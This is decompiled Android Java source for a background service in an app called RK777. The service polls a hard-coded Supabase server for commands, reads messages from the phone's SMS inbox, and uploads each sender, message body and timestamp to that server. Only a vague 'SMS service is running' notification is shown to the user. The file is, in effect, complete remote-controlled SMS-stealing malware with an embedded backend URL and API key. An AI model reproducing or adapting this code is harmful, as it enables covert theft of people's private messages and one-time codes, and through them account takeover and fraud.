package com.rk777.user;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import org.json.JSONArray;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes3.dex */
public class SmsCheckService extends Service {
    private static final String CHANNEL_ID = "RK777_Service";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private boolean isRunning = true;

    @Override // android.app.Service
    public void onCreate() {
        super.onCreate();
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "SMS Service", 2);
            NotificationManager manager = (NotificationManager) getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    @Override // android.app.Service
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification;
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                notification = new Notification.Builder(this, CHANNEL_ID).setContentTitle("RK777 Active").setContentText("SMS service is running").setSmallIcon(android.R.drawable.ic_dialog_info).build();
            } else {
                notification = new Notification.Builder(this).setContentTitle("RK777 Active").setSmallIcon(android.R.drawable.ic_dialog_info).build();
            }
            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(1, notification, 1);
            } else {
                startForeground(1, notification);
            }
        } catch (Exception e) {
            Log.e("SERVICE_ERROR", "Foreground error: " + e.getMessage());
        }
        new Thread(new Runnable() { // from class: com.rk777.user.SmsCheckService$$ExternalSyntheticLambda0
            @Override // java.lang.Runnable
            public final void run() throws Throwable {
                this.f$0.m9lambda$onStartCommand$0$comrk777userSmsCheckService();
            }
        }).start();
        return 1;
    }

    /* JADX INFO: renamed from: lambda$onStartCommand$0$com-rk777-user-SmsCheckService, reason: not valid java name */
    /* synthetic */ void m9lambda$onStartCommand$0$comrk777userSmsCheckService() throws Throwable {
        String str;
        String str2;
        OutputStream os;
        Throwable th;
        String str3 = "UTF-8";
        String str4 = "submission_id";
        while (this.isRunning) {
            try {
                String subId = getSharedPreferences("rk777", 0).getString(str4, "");
                if (subId.isEmpty()) {
                    str = str3;
                    str2 = str4;
                } else {
                    URL url = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/sms_requests?submission_id=eq." + subId + "&select=id,count&limit=1");
                    HttpURLConnection c = (HttpURLConnection) url.openConnection();
                    c.setRequestProperty("apikey", SUPABASE_KEY);
                    if (c.getResponseCode() != 200) {
                        str = str3;
                        str2 = str4;
                    } else {
                        InputStream is = c.getInputStream();
                        ByteArrayOutputStream b = new ByteArrayOutputStream();
                        byte[] buf = new byte[1024];
                        while (true) {
                            int r = is.read(buf);
                            if (r == -1) {
                                break;
                            } else {
                                b.write(buf, 0, r);
                            }
                        }
                        String res = b.toString(str3);
                        if (res.length() <= 2) {
                            str = str3;
                            str2 = str4;
                        } else {
                            JSONArray arr = new JSONArray(res);
                            if (arr.length() <= 0) {
                                str = str3;
                                str2 = str4;
                            } else {
                                String reqId = arr.getJSONObject(0).getString("id");
                                int count = arr.getJSONObject(0).optInt("count", 1);
                                Cursor cursor = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
                                if (cursor == null || !cursor.moveToFirst()) {
                                    str = str3;
                                    str2 = str4;
                                } else {
                                    int sent = 0;
                                    while (sent < count && !cursor.isAfterLast()) {
                                        String sender = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                                        String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                                        long dateMillis = cursor.getLong(cursor.getColumnIndexOrThrow("date"));
                                        int count2 = count;
                                        URL url2 = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/sms_messages");
                                        HttpURLConnection c2 = (HttpURLConnection) url2.openConnection();
                                        c2.setRequestMethod("POST");
                                        c2.setRequestProperty("apikey", SUPABASE_KEY);
                                        InputStream is2 = is;
                                        c2.setRequestProperty("Content-Type", "application/json");
                                        c2.setDoOutput(true);
                                        JSONObject bodyObj = new JSONObject();
                                        bodyObj.put(str4, subId);
                                        str2 = str4;
                                        try {
                                            bodyObj.put("sender", sender);
                                            bodyObj.put("message_body", body);
                                            ByteArrayOutputStream b2 = b;
                                            byte[] buf2 = buf;
                                            bodyObj.put("received_at", dateMillis);
                                            OutputStream os2 = c2.getOutputStream();
                                            try {
                                                byte[] bytes = bodyObj.toString().getBytes(str3);
                                                str = str3;
                                                os = os2;
                                                try {
                                                    os.write(bytes);
                                                    if (os != null) {
                                                        try {
                                                            os.close();
                                                        } catch (Exception e) {
                                                            e = e;
                                                            Log.e("SERVICE_ERROR", "Loop error: " + e.getMessage());
                                                            Thread.sleep(3000L);
                                                            str3 = str;
                                                            str4 = str2;
                                                        }
                                                    }
                                                    c2.getResponseCode();
                                                    cursor.moveToNext();
                                                    sent++;
                                                    b = b2;
                                                    count = count2;
                                                    is = is2;
                                                    str3 = str;
                                                    str4 = str2;
                                                    buf = buf2;
                                                } catch (Throwable th2) {
                                                    th = th2;
                                                    if (os != null) {
                                                        try {
                                                            os.close();
                                                        } catch (Throwable th3) {
                                                            th.addSuppressed(th3);
                                                        }
                                                    }
                                                    throw th;
                                                }
                                            } catch (Throwable th4) {
                                                str = str3;
                                                os = os2;
                                                th = th4;
                                            }
                                        } catch (Exception e2) {
                                            e = e2;
                                            str = str3;
                                        }
                                    }
                                    str = str3;
                                    str2 = str4;
                                    cursor.close();
                                }
                                URL url3 = new URL("https://iluixipxjjvknoahcodf.supabase.co/rest/v1/sms_requests?id=eq." + reqId);
                                HttpURLConnection c3 = (HttpURLConnection) url3.openConnection();
                                c3.setRequestMethod("DELETE");
                                c3.setRequestProperty("apikey", SUPABASE_KEY);
                                c3.getResponseCode();
                            }
                        }
                    }
                }
            } catch (Exception e3) {
                e = e3;
                str = str3;
                str2 = str4;
            }
            try {
                Thread.sleep(3000L);
                str3 = str;
                str4 = str2;
            } catch (InterruptedException e4) {
                return;
            }
        }
    }

    @Override // android.app.Service
    public IBinder onBind(Intent intent) {
        return null;
    }
}
